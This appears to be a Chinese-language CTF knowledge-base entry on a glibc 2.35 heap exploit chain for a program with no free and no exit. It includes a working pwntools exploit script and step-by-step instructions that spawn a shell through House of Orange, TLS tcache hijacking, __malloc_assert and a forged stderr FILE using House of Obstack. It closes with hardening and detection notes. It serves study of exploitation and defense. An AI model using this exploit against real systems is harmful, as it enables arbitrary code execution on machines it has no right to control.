---
id: binary-pwn-heap-glibc235-nofree-noexit-orange-mmap-tcache-kiwi-obstack-system
title: 无 free/无 exit/只能操作最新 chunk 的 2.35 堆题全链：House of Orange 泄堆 → mmap 溢出劫持 TLS tcache 任意分配泄 libc → 改 top size 触发 __malloc_assert + 伪造 stderr 走 House of Obstack 调 system
type: scenario
domain: binary
path: binary/pwn/heap
technique: glibc235-nofree-noexit-orange-mmap-tcache-kiwi-obstack-chain
tags:
- pwn
- heap
- glibc
- glibc235
- no-free
- house-of-orange
- mmap
- tcache
- house-of-kiwi
- house-of-obstack
- malloc-assert
- fsop
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1146
  verified_at: '2026-12-13T10:47:21+08:00'
  notes: 已对照原文全文核对，原文无图片；orange 页对齐 0xd51 泄堆、mmap/TLS tcache 任意分配泄 libc、top size 0x10 触发 malloc_assert、改 stderr 走 obstack xsputn 调 system 的三段链与原文 exp 一致；已修正 obstack extra_arg 偏移描述（+0x48 为指针、+0x40 为字符串），未复跑
url: /docs/binary/pwn/heap/binary-pwn-heap-glibc235-nofree-noexit-orange-mmap-tcache-kiwi-obstack-system/
draft: false
kb_aliases:
- 无 free 无 exit 堆题
- 只能操作最新 chunk 无索引
- 2.35 House of Orange 泄堆
- mmap 大块溢出改 tcache 指针
- top chunk size 0x10 触发 __malloc_assert
- stderr 全局指针改指伪造 FILE
- House of Kiwi + House of Obstack
---

## 一句话结论

程序没有 free、不调用 exit、每次循环只能写"最新申请的那一个 chunk"，唯一漏洞是 `gets` 堆溢出——这种 2.35 场景可以走三段链：① 覆盖 top chunk size 为页对齐小值（本环境 0xd51）再申请更大的块，让 `sysmalloc` 把旧 top `_int_free` 进 unsorted bin，排序进 largebin 后用 `fd_nextsize` 自指泄出堆基址；② 申请大于 `mp_.mmap_threshold` 的块（mmap 区紧邻 libc），溢出改写 TLS 的 tcache 指针指向堆上伪造的 `tcache_perthread_struct`，获得任意地址分配并读出 largebin 区里的 libc 指针；③ 用任意分配把 top size 改成 0x10，再 malloc 大块使 `sysmalloc` 断言失败进入 `__malloc_assert → __fxprintf(NULL)`，此时把 libc 的 `stderr` 全局指针改指堆上伪 FILE，vfprintf 输出经 `_IO_sputn` 调用到 obstack 的 xsputn，`CALL_CHUNKFUN` 以 `system("/bin/sh")` 拿到 shell。

## 原理

- **场景约束**：`main` 死循环不返回、无 free、无 exit；每轮 `malloc(用户可控 size)` 后 `gets(pkt->data)` 写数据，首字节为 1 时打印、为 0 时回 PONG。所有现有块都不可再写，因此常规的 UAF/FSOP(exit) 打法全部不可用，必须先用分配器自身行为"造"出被释放块与地址泄露。
- **① House of Orange（2.35 版）**：`sysmalloc` 在 brk 扩展前断言旧 top 满足 `old_size >= MINSIZE && prev_inuse && (old_top + old_size) 页对齐`。把 top size 改成 `(0x21000 - 0x290 - 0x20) & 0xfff | 1 = 0xd51`（使 `old_top + 0xd50` 正好落到页边界），再申请 0xd48（nb 0xd50；top 需 ≥ nb+MINSIZE 才直取，故必然走 sysmalloc）——断言通过后旧 top 被释放进 unsorted bin。随后一次小分配触发 bin 排序，该大块进入 largebin，`fd_nextsize/bk_nextsize` 指向自身所在的堆地址，打印其内容即泄出堆基址（本环境 `heapbase = leak - 0x2b0`）。
- **② mmap + TLS tcache 劫持**：申请 0x22000（> 默认 mmap_threshold 128KB）得到与 libc 映射相邻的 mmap 块；`gets` 溢出到"块尾 + 0x16e0"改写 TLS 中的 `tcache` 指针，使其指向事先放在堆上的伪造 `tcache_perthread_struct`（`counts` 在 0x0、`entries` 在 0x80，entries 存原始指针不受 safe-linking 加密）。令 `counts[0]=1, entries[0]=heapbase+0x580`（largebin 大块 -0x10），下一次 `malloc(0x10)` 返回该地址，打印其中残留的 arena 指针得到 libc（本环境 `libc = leak - 0x21a260`）。
- **③ 触发 __malloc_assert（House of Kiwi 触发面）**：把伪造结构的 `entries[2]` 设为 top chunk 地址（本环境 `heapbase+0x21d40`），一次 `malloc(0x30)` 后写入三个 0x10，把 top size 改成 0x10（小于 MINSIZE）；再 `malloc(0x1000)` 使 `sysmalloc` 断言 `old_size >= MINSIZE` 失败 → `__malloc_assert → __assert_fail_base → __fxprintf(NULL, ...)`，`fp` 取全局 `stderr`。
- **④ 伪造 stderr 指向堆**：把 `entries[0]` 改成 `libc.sym.stderr - 0x10`（`stderr` 是 libc 中指向 `_IO_2_1_stderr_` 的全局指针），分配 0x10 后程序把 sz 写在 `stderr-0x10`、payload 从 `stderr-0x8` 写入 `_IO_file_jumps` 与伪造 FILE 地址——于是全局 `stderr` 指向堆上的伪 FILE（本环境 `fp = heapbase`）。
- **⑤ House of Obstack 完成调用**：伪 FILE 的 obstack 指针在 +0xe0（`_IO_obstack_file`），设为 fp 自身，obstack 字段与 FILE 字段重叠：`+0x38=system`（chunkfun）、`+0x40="/bin/sh"`（extra_arg 指向的字符串）、`+0x48=fp+0x40`（extra_arg 指针）、`+0x50=1`（use_extra_arg）；`+0x88` 给可写 lock 地址，`+0xd8` 的 vtable 取段内合法表错位地址 `_IO_file_jumps-0x240`（原文注释中的旧写法为 `_IO_obstack_jumps+0x20`），使 `__vfprintf_internal` 的 outstring → `_IO_sputn` 执行 `call [vtable+0x38]` 时落到 obstack 的 xsputn，经 `obstack_grow → _obstack_newchunk → CALL_CHUNKFUN` 调 `system("/bin/sh")`。
- **为什么成立（本质）**：无 free/无出口时用 orange 制造"免费"的 unsorted/largebin 块、用 mmap/TLS 把 tcache 管理结构变成任意分配器，再用 malloc 断言把控制流引入 IO 输出路径；vtable 用段内合法跳表的错位地址绕过 `_IO_vtable_check`，最后借 obstack 内部函数指针完成 RCE。

## 触发条件

- glibc 2.35 环境（示例 libc 的 `_IO_wfile_jumps`/`_IO_file_jumps`/`system` 等偏移需匹配）。
- 程序无 free、不调用 exit、每次只能写最新申请的 chunk；存在不限长堆溢出（`gets`）且 size 无上限（能申请 > mmap_threshold 的块）。
- 能按顺序重复 malloc 同一 size 类以消费伪造 tcache 的 entries。
- 需要知道到 TLS tcache 指针的溢出偏移（本环境 0x16e0）与 top chunk 地址等堆布局偏移。

## 利用步骤

1. `do(0x10, 'a'*0x10 + p64(0xd51))` 改 top size；`do(0xd48, 'b')` 触发 sysmalloc 把旧 top 释放进 unsorted bin。
2. 一次小分配使其排序进 largebin，`do(0x10, ...)` 打印读出堆地址，得 `heapbase`。
3. 在堆上布置伪造 `tcache_perthread_struct`（counts 只置必要类、entries 指向 `heapbase+0x580` 与 `fake-0x10`）。
4. `do(0x22000, 'a'*(0x22000+0x16e0) + p64(fake_struct))` 溢出改 TLS tcache 指针。
5. `do(0x10, ...)` 读 largebin 残留指针泄 libc；`do(0x28, cyclic(8)+tcache_struct2)` 重写伪造结构，把 entries 换成 `stderr-0x10`、`heapbase`、top 地址。
6. 构造伪 FILE 载荷（obstack 字段 + system + "/bin/sh" + vtable 错位地址）。
7. `do(0x10, p64(_IO_file_jumps)+p64(fp))` 改全局 stderr；`do(0x20, payload[8:])` 写伪 FILE。
8. `do(0x30, p64(0x10)*3)` 改 top size=0x10；`do(0x1000, cyclic(1))` 触发 `__malloc_assert` → `__fxprintf` → obstack xsputn → `system("/bin/sh")`。

## PoC

```python
# 原文 exp 关键片段（do(sz, data) 为菜单封装）
# 0x21000 - 0x290 - 0x20 & 0xfff = 0xd51
do(0x10, b'a' * 0x10 + pack(0xd51))      # 改 top size（页对齐 + PREV_INUSE）
do(0xd48, b"b")                           # sysmalloc 释放旧 top 进 unsorted
do(0x10, b"\x01\x00\x00\x00\x00\x00\x00") # 打印泄堆，heapbase = leak - 0x2b0

fake_tcache_struct = heapbase + 0x2f0
tcache_struct = flat({
    0x00: p16(1) * 2 + p16(0) * 62,
    0x80: pack(heapbase + 0x580) + p64(fake_tcache_struct - 0x10) + pack(0) * 62,
})
do(0x2a8, pack(2) + tcache_struct)
do(0x22000, b"a" * (0x22000 + 0x16e0) + pack(fake_tcache_struct))  # 改 TLS tcache 指针

do(0x10, b"\x01\x00\x00\x00\x00\x00\x00") # 泄 libc：libc = leak - 0x21a260

tcache_struct2 = flat({
    0x00: p16(1) * 3 + p16(0) * 61,
    0x80: pack(libc.sym.stderr - 0x10) + p64(heapbase)
          + pack(heapbase + 0x21d40) + pack(0) * 61,   # top chunk 地址
})
do(0x28, cyclic(8) + tcache_struct2)      # 重写伪造 tcache 结构

fp = heapbase
io_payload = flat({
    0x18: pack(1), 0x20: pack(0), 0x28: pack(1), 0x30: pack(0),
    0x38: pack(libc.sym.system),          # obstack.chunkfun
    0x40: b"/bin/sh\x00",                 # obstack.extra_arg
    0x48: pack(fp + 0x40), 0x50: pack(1), # use_extra_arg
    0x88: pack(heapbase + 0x200),         # _lock
    0xd8: pack(libc.sym._IO_file_jumps - 0x240),  # 原文注释旧写法: _IO_obstack_jumps+0x20
    0xe0: pack(fp),                       # _IO_obstack_file.obstack = fp
}, filler=b"\x00")

do(0x10, pack(libc.sym._IO_file_jumps) + pack(fp))  # 改 stderr 全局指针
do(0x20, io_payload[0x8:])                           # 写伪 FILE
do(0x30, pack(0x10) * 3)                             # 经 entries[2] 改 top size=0x10
do(0x1000, cyclic(0x1))                              # __malloc_assert → system
```

原文在 gdb 中确认了 unsorted/largebin 的状态、TLS tcache 指针改写后的 tcache 视图、`__malloc_assert` 调用链与最终拿 shell；PoC 为原文 exp 整理，未复跑，偏移依赖具体 libc 与堆布局。

## 变体与关联

- **① 泄堆段**：House of Orange 现代（2.29+）变体，与 `binary-pwn-heap-house-of-orange-topchunk-fsop-io-list-all-system`（2.23–2.26 FSOP 收尾）共享 top 伪造成页对齐小值的思路，但本链只用它制造泄露与可切的 unsorted/largebin 块，收尾换成 2.35 可用的 IO 路径。
- **② 任意分配段**：详见 `binary-pwn-heap-mmap-threshold-tls-tcache-pointer-hijack`（mmap_threshold/TLS tcache 指针/entries 原始指针）。
- **③ 触发段**：House of Kiwi（`__malloc_assert → __fxprintf/fflush(stderr)`）在 `binary-pwn-heap-house-of-kiwi-malloc-assert-file-jumps-sync-setcontext` 中对应 `_IO_file_sync` 槽 + setcontext 的打法；本链改为在 `__fxprintf` 的 vfprintf 输出路径上完成劫持（`_IO_sputn` 的 xsputn 槽）。
- **⑤ 载荷段**：House of Obstack 的 obstack chunkfun 调 system 结构见 `binary-pwn-heap-house-of-obstack-io-obstack-jumps-xsputn-chunkfun-system-orw`（由 exit 的 `_IO_flush_all` 的 overflow 槽进入），本链由 `__malloc_assert→vfprintf` 的 xsputn 槽进入，入口与 vtable 取值不同。
- **边界**：无 free/无 exit/只能写最新块是前提；`_IO_file_jumps-0x240` 与 obstack 跳表位置、TLS 偏移、top 地址偏移都需按目标 libc/堆布局核对；程序若有 size 上限或定长 read，则 ①② 均不成立。

## 检测与防御

- **加固**：限制输入长度（`fgets`/`read` 定长）、限制可申请 size 上限、拒绝超过 mmap_threshold 的分配或强制 brk；保持 glibc 升级与断言检查。
- **检测**：top size 变成页对齐小值、超大 mmap 块后紧跟越界写、tcache 管理结构指针指向堆内非初始位置、entries 含 libc/全局地址、`stderr` 全局指针被改为堆地址、退出/断言路径出现伪 FILE（vtable 为 `_IO_file_jumps-0x240` 等错位值）。
- **缓解**：对 `stderr`/`_IO_list_all` 等全局指针做写保护或完整性校验；对 tcache 指针与 entries 做校验；CFI/影子栈限制 obstack 等结构体内函数指针调用。
